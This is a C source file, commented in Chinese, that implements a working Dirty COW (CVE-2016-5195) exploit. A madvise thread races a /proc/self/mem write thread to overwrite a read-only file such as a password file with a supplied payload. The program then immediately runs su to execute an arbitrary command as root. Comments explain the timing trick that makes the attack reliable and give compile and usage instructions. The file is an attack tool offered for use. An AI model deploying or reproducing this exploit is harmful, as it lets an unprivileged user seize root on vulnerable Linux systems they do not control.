#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <stdint.h>

/* Dirty COW (CVE-2016-5195) 等长覆盖 + 同进程内立刻提权。
 *
 * 为什么必须把「命中检测」和「su」放进同一个进程：
 * Dirty COW 改的是 page cache。进程退出后缓存页可能被回收/重读，文件内容立刻退回磁盘原值。
 * 分两次命令调用（先改、再另起一次 su）几乎必然错过窗口，表现为
 * `md5sum` 已经是新值但下次读又是旧值 / `su: Authentication failed`。
 *
 * 编译: gcc -std=gnu99 -pthread -O2 -o cowexec cowexec.c
 * 用法: ./cowexec <target> <payload-file> <cmd-to-run-as-root>
 */

static volatile char *map_base;
static unsigned char *payload;
static size_t paylen;
static volatile int stop_flag = 0;
static int hit = 0;

static void *madv_thread(void *a) {
    while (!stop_flag) madvise((void *)map_base, 4096, MADV_DONTNEED);
    return NULL;
}

static void *write_thread(void *a) {
    int fm = open("/proc/self/mem", O_RDWR);
    if (fm < 0) return NULL;
    while (!stop_flag) {
        lseek(fm, (off_t)(uintptr_t)map_base, SEEK_SET);
        if (write(fm, payload, paylen) <= 0) { /* keep hammering */ }
    }
    return NULL;
}

int main(int argc, char **argv) {
    if (argc < 4) { fprintf(stderr, "usage: %s <target> <payload> <cmd>\n", argv[0]); return 1; }

    FILE *fp = fopen(argv[2], "rb");
    if (!fp) { perror("payload"); return 1; }
    fseek(fp, 0, SEEK_END); paylen = ftell(fp); fseek(fp, 0, SEEK_SET);
    payload = malloc(paylen + 1);
    if (fread(payload, 1, paylen, fp) != paylen) { perror("read"); return 1; }
    fclose(fp);

    int fdin = open(argv[1], O_RDONLY);
    if (fdin < 0) { perror("open"); return 1; }
    map_base = mmap(NULL, 4096, PROT_READ, MAP_PRIVATE, fdin, 0);
    if (map_base == MAP_FAILED) { perror("mmap"); return 1; }

    pthread_t t1, t2;
    pthread_create(&t1, NULL, madv_thread, NULL);
    pthread_create(&t2, NULL, write_thread, NULL);

    /* 读自己的私有映射判断，比 reopen 读文件更快也更靠谱 */
    int i;
    for (i = 0; i < 3000 && !hit; i++) {
        usleep(20000);
        if (memcmp((const void *)map_base, payload, paylen) == 0) hit = 1;
    }
    stop_flag = 1;
    pthread_join(t1, NULL);
    pthread_join(t2, NULL);
    fprintf(stderr, "[*] changed=%d\n", hit);
    if (!hit) return 2;

    setenv("HOME", "/root", 1);
    execl("/bin/su", "su", "root", "-c", argv[3], (char *)NULL);
    execl("/usr/bin/su", "su", "root", "-c", argv[3], (char *)NULL);
    perror("execl su");
    return 3;
}
